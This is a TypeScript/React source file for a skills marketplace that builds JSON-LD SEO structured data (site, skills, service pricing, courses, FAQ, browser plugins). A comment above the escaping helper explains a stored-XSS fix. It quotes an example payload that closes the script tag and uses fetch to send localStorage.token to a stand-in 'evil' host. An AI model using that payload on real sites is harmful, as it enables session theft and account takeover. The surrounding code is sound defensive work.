/**
 * JSON-LD Structured Data helpers for SEO.
 * All components render <script type="application/ld+json"> tags.
 */

const BASE_URL = process.env.NEXT_PUBLIC_BASE_URL || 'https://skills.rehomi.com';

/**
 * JSON-LD 安全序列化（2026-10-12 二轮质检 H-1，存储型 XSS 修复）。
 *
 * `JSON.stringify` **不转义** `<` / `>` / `&`，而 HTML 解析器遇到 `</script>`
 * 会提前终止脚本块：用户可控字段（昵称 / 团名 / 技能名 / 简介）里注入
 * `</script><script>fetch('//evil/'+localStorage.token)</script>` 即可在
 * 受害者浏览器同源执行 → 读走 JWT → 账号接管（管理员中招 = 全站沦陷）。
 *
 * 统一转义为 `\u003c` / `\u003e` / `\u0026`：JSON 解析器会还原成原字符
 * （SEO 消费方无感），HTML 解析器看不到 `</script>` 序列。**所有**
 * dangerouslySetInnerHTML 注入 JSON-LD 的位置必须走本函数。
 */
export function jsonLdHtml(data: unknown): string {
  return JSON.stringify(data)
    .replace(/</g, '\\u003c')
    .replace(/>/g, '\\u003e')
    .replace(/&/g, '\\u0026');
}

/* ── WebSite ────────────────────────────────────── */

export function WebSiteSchema() {
  const data = {
    '@context': 'https://schema.org',
    '@type': 'WebSite',
    name: 'SkillDepot',
    url: BASE_URL,
    description: 'Discover, share, and download AI Agent skills. The open marketplace for AI-powered tools and workflows.',
    inLanguage: ['zh-CN', 'en-US'],
    potentialAction: {
      '@type': 'SearchAction',
      target: {
        '@type': 'EntryPoint',
        urlTemplate: `${BASE_URL}/skills?query={search_term_string}`,
      },
      'query-input': 'required name=search_term_string',
    },
  };

  return <script type="application/ld+json" dangerouslySetInnerHTML={{ __html: jsonLdHtml(data) }} />;
}

/* ── Organization ───────────────────────────────── */

export function OrganizationSchema() {
  const data = {
    '@context': 'https://schema.org',
    '@type': 'Organization',
    name: 'SkillDepot',
    url: BASE_URL,
    logo: `${BASE_URL}/logo.svg`,
    description: 'AI Agent Skills Marketplace — discover, share, and download AI-powered skills for cross-border ecommerce (Alibaba International Station, Amazon, Shopify, WordPress, independent stores) and developer workflows.',
    sameAs: [
      'https://github.com/jack12w/agent-skill-platform',
    ] as string[],
  };

  return <script type="application/ld+json" dangerouslySetInnerHTML={{ __html: jsonLdHtml(data) }} />;
}

/* ── SoftwareApplication (Skill detail) ──────────── */

export function SkillSchema(skill: {
  id?: string;
  name?: string;
  slug?: string;
  summary?: string;
  short_summary?: string;
  tags?: string[];
  cover_url?: string;
  owner_user?: { name?: string; email?: string };
  /** 原创作者（团队技能 owner_user 为 null，靠它还原作者） */
  author?: { name?: string };
  owner_team?: { name?: string };
  stats?: {
    likes_total?: number;
    downloads_total?: number;
    total_score?: number;
  };
  created_at?: string;
  updated_at?: string;
}) {
  if (!skill || !skill.name) return null;
  const data = {
    '@context': 'https://schema.org',
    '@type': 'SoftwareApplication',
    name: skill.name,
    description: skill.short_summary || skill.summary || '',
    applicationCategory: 'AIApplication',
    operatingSystem: 'All',
    url: `${BASE_URL}/skills/${skill.slug || skill.id}`,
    image: skill.cover_url || `${BASE_URL}/favicon.svg`,
    // 团队技能 owner_user 为 null，回退到原创作者；再退到团队（Organization）
    author: (() => {
      const personName = skill.owner_user?.name || skill.author?.name;
      if (personName) return { '@type': 'Person', name: personName };
      if (skill.owner_team?.name) return { '@type': 'Organization', name: skill.owner_team.name };
      return undefined;
    })(),
    datePublished: skill.created_at,
    dateModified: skill.updated_at,
    keywords: skill.tags?.join(', ') || '',
    aggregateRating: skill.stats
      ? {
          '@type': 'AggregateRating',
          ratingValue: skill.stats.total_score || 5,
          bestRating: 10,
          ratingCount: Math.max(
            Number(skill.stats.likes_total) + Number(skill.stats.downloads_total),
            1,
          ),
        }
      : undefined,
    offers: {
      '@type': 'Offer',
      price: '0',
      priceCurrency: 'USD',
    },
  };

  return <script type="application/ld+json" dangerouslySetInnerHTML={{ __html: jsonLdHtml(data) }} />;
}

/* ── ItemList (Skills listing page) ──────────────── */

export function SkillListSchema({ skills }: { skills: Array<{ name: string; slug?: string; id?: string }> }) {
  if (!Array.isArray(skills) || skills.length === 0) return null;
  const data = {
    '@context': 'https://schema.org',
    '@type': 'ItemList',
    itemListElement: skills.map((s, i) => ({
      '@type': 'ListItem',
      position: i + 1,
      name: s.name,
      url: `${BASE_URL}/skills/${s.slug || s.id}`,
    })),
  };

  return <script type="application/ld+json" dangerouslySetInnerHTML={{ __html: jsonLdHtml(data) }} />;
}

/* ── BreadcrumbList ──────────────────────────────── */

export function BreadcrumbSchema({ items }: { items: Array<{ name: string; url: string }> }) {
  if (!Array.isArray(items) || items.length === 0) return null;
  const data = {
    '@context': 'https://schema.org',
    '@type': 'BreadcrumbList',
    itemListElement: items.map((item, i) => ({
      '@type': 'ListItem',
      position: i + 1,
      name: item.name,
      item: item.url,
    })),
  };

  return <script type="application/ld+json" dangerouslySetInnerHTML={{ __html: jsonLdHtml(data) }} />;
}

/* ── AI FDE：服务 + 价目（Service / OfferCatalog） ── */

/**
 * FDE 派驻服务。价格全部来自页面公开口径，写死在这里而不是从 API 取 ——
 * 结构化数据和页面文案一旦分头维护就会漂移，而这两处对不齐比没有结构化数据更糟。
 */
export function FdeServiceSchema() {
  const url = `${BASE_URL}/ai-fde`;
  const data = {
    '@context': 'https://schema.org',
    '@type': 'Service',
    name: 'AI FDE 派驻服务',
    alternateName: 'Forward Deployed Engineer 前置部署工程师',
    serviceType: 'AI 落地交付 · 派驻工程师',
    description:
      '面向阿里巴巴国际站卖家与外贸企业的 AI 派驻交付服务。工程师进驻业务现场，交付可运行的 AI 工作流、知识库、智能体与销售 SOP，而不是课程或代运营。按里程碑付款：签约 50%、测试完 30%、正式运行 20%。',
    url,
    provider: {
      '@type': 'Organization',
      name: 'SkillDepot',
      url: BASE_URL,
      logo: `${BASE_URL}/logo.svg`,
    },
    areaServed: { '@type': 'Country', name: '中国' },
    availableLanguage: ['zh-CN'],
    audience: {
      '@type': 'BusinessAudience',
      name: '跨境电商卖家、外贸团队、阿里巴巴国际站商家',
    },
    offers: {
      '@type': 'Offer',
      name: 'FDE 现场诊断（3–4 小时）',
      price: '1980',
      priceCurrency: 'CNY',
      url,
      availability: 'https://schema.org/InStock',
      description: '上门把 1 个智能体 + 3 项 Skill 配出来跑通，产出场景清单与验收标准。签约任一档年包全额抵扣。',
    },
    hasOfferCatalog: {
      '@type': 'OfferCatalog',
      name: 'FDE 服务档位',
      itemListElement: [
        {
          '@type': 'Offer',
          name: 'FDE 现场诊断',
          price: '1980',
          priceCurrency: 'CNY',
          url,
          description: '3–4 小时现场诊断，签约年包后全额抵扣。',
        },
        {
          '@type': 'Offer',
          name: 'L1 快配年包（1–5 人团队）',
          price: '10800',
          priceCurrency: 'CNY',
          url,
          description: '上门装调验 3 次、共创工作坊 1 次、方案设计 1 份、1v1 培训 1 次、沙龙 2 场、复盘 2 次，交付 10–15 天。',
        },
        {
          '@type': 'Offer',
          name: 'L2 标准年包（5–15 人团队）',
          price: '21800',
          priceCurrency: 'CNY',
          url,
          description: '上门装调验 6 次、工作坊 4 次、1v1 培训 3 次、沙龙 4 场 + 经营看板、复盘 4 次、三方系统对接 1 个，交付 18–25 天。',
        },
        {
          '@type': 'Offer',
          name: 'L3 定制年包（集团 / 多业务线）',
          price: '38000',
          priceCurrency: 'CNY',
          url,
          description: '¥38,000 起，按人天与项目范围报价，52k / 78k / 120k 四档区间，交付 6–12 周。',
        },
      ],
    },
  };

  return <script type="application/ld+json" dangerouslySetInnerHTML={{ __html: jsonLdHtml(data) }} />;
}

/* ── AI FDE：四堂课（ItemList of Course） ─────────── */

/**
 * ⚠️ 诚实前提（2026-12 核实）：这里拿不到 Google 课程富媒体。
 *
 * Google 的 Course 富媒体要求 ① 独立的课程详情页（一门课一个 URL）
 * ② offers ③ hasCourseInstance 带 courseMode + courseWorkload。
 * 我们是落地页上并排列四门课、没有单独详情页（工具卡还在登录墙后），
 * 所以这段 markup 的实际作用只剩「让引擎看懂这里有四门什么课」，
 * 不要指望搜索结果里出现课程卡片。想要富媒体得先给四堂课各开一个
 * 公开详情页，那是另一件事。
 */
export function FdeCourseListSchema({
  courses,
}: {
  courses: Array<{ no: string; label: string; title: string; items: string[]; output: string }>;
}) {
  if (!Array.isArray(courses) || courses.length === 0) return null;
  const url = `${BASE_URL}/ai-fde`;
  const data = {
    '@context': 'https://schema.org',
    '@type': 'ItemList',
    name: 'Accio Work 四堂课 · 学员工具卡',
    description: '面向阿里巴巴国际站卖家的四堂 AI 实战课：AI 基建、营销获客、业务转化、优化与运营。每堂课配一张在线工具卡，填完即成为企业自己的知识库与 SOP。',
    numberOfItems: courses.length,
    itemListElement: courses.map((c, i) => ({
      '@type': 'ListItem',
      position: i + 1,
      item: {
        '@type': 'Course',
        name: `${c.label}：${c.title}`,
        description: `覆盖 ${c.items.join('、')}。填完产出：${c.output}。`,
        url,
        inLanguage: 'zh-CN',
        isAccessibleForFree: true,
        teaches: c.items,
        educationalLevel: 'Beginner',
        provider: {
          '@type': 'Organization',
          name: 'SkillDepot',
          url: BASE_URL,
        },
        // offers 是 Google 课程富媒体的硬性要求之一；课程本身免费，价格写 0
        offers: {
          '@type': 'Offer',
          category: 'Free',
          price: '0',
          priceCurrency: 'CNY',
          availability: 'https://schema.org/InStock',
          url,
        },
        hasCourseInstance: {
          '@type': 'CourseInstance',
          courseMode: 'Online',
          courseWorkload: 'PT2H',
        },
      },
    })),
  };

  return <script type="application/ld+json" dangerouslySetInnerHTML={{ __html: jsonLdHtml(data) }} />;
}

/* ── 通用 FAQPage ───────────────────────────────── */

/**
 * ⚠️ 诚实前提（2026-12 核实）：Google 的 FAQ 富媒体已于 2026-05-07 全站下线
 * （2023-08 起就只留给政府/医疗站，2026-06 连文档都删了）。
 *
 * 也就是说这段 markup 在 Google 搜索结果里**不会产生任何可见变化**，
 * 加了不加排名也不变。保留它的理由只有两个：Bing 等其他引擎可能仍在消费；
 * 以及 FAQ 是真内容，schema.org 层面本来就该标。
 * 不要把它当 SEO 成果汇报，也不要为了它去堆假问答 —— Google 结构化数据
 * 政策要求标记内容必须是页面上可见的原文。
 */
export function FaqPageSchema({ faqs }: { faqs: Array<{ q: string; a: string }> }) {
  if (!Array.isArray(faqs) || faqs.length === 0) return null;
  const data = {
    '@context': 'https://schema.org',
    '@type': 'FAQPage',
    mainEntity: faqs.map((f) => ({
      '@type': 'Question',
      name: f.q,
      acceptedAnswer: { '@type': 'Answer', text: f.a },
    })),
  };

  return <script type="application/ld+json" dangerouslySetInnerHTML={{ __html: jsonLdHtml(data) }} />;
}

/* ── 插件市场：SoftwareApplication + 订阅档 ────────── */

export type PluginOfferInput = {
  name: string;
  price: string;
  priceCurrency: string;
  description?: string;
  availability?: string;
  url?: string;
};

/**
 * 浏览器扩展（SoftwareApplication）。
 *
 * Google 的软件应用富媒体要求：name + 至少一个 Offer（price / priceCurrency /
 * availability）。**不写 aggregateRating / review** —— 平台没有公开评分体系，
 * 编一个评分属于「结构化数据与页面不一致」，轻则丢富媒体，重则手动操作。
 *
 * 价格由调用方从 /api/plugins 实时传入，这里不做任何默认值：
 * 一旦写死，促销到期就会与页面展示价不一致。
 */
export function PluginSoftwareAppSchema({
  name,
  url,
  description,
  applicationCategory = 'BusinessApplication',
  operatingSystem = 'Chrome, Microsoft Edge',
  features,
  offers,
}: {
  name: string;
  url: string;
  description: string;
  applicationCategory?: string;
  operatingSystem?: string;
  features?: string[];
  offers?: PluginOfferInput[];
}) {
  const data: Record<string, unknown> = {
    '@context': 'https://schema.org',
    '@type': 'SoftwareApplication',
    name,
    description,
    url,
    applicationCategory,
    operatingSystem,
    inLanguage: 'zh-CN',
    softwareRequirements: 'Chrome 或 Microsoft Edge 等 Chromium 内核浏览器，需开启开发者模式以加载扩展包',
    provider: {
      '@type': 'Organization',
      name: 'SkillDepot',
      url: BASE_URL,
      logo: `${BASE_URL}/logo.svg`,
    },
  };

  if (Array.isArray(features) && features.length > 0) {
    data.featureList = features;
  }

  // 没有 offer 就整个不写 offers：空的 offers 数组比没有更糟（schema 校验会报错）
  if (Array.isArray(offers) && offers.length > 0) {
    data.offers = offers.map((o) => ({
      '@type': 'Offer',
      name: o.name,
      price: o.price,
      priceCurrency: o.priceCurrency,
      availability: o.availability || 'https://schema.org/InStock',
      url: o.url || url,
      ...(o.description ? { description: o.description } : {}),
    }));
  }

  return <script type="application/ld+json" dangerouslySetInnerHTML={{ __html: jsonLdHtml(data) }} />;
}
